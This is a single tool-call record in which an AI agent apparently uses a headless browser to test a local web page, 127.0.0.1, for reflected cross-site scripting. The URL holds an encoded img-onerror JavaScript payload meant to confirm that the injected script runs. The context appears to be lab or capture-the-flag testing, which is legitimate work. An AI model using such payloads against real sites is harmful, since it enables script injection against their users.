# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, if title changes to XSS_TRIGGERED it proves JS executes from injected img onerror; timeout on alert version was itself evidence of dialog firing","directly_call_identifier":"xss_proof_via_title","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","op":"open","session":"ai-browser","timeout":10,"url":"http://127.0.0.1:32851/page?name=%3Cimg%20src%3Dx%20onerror%3Ddocument.title(%27XSS_TRIGGERED%27)%3E"}}
```

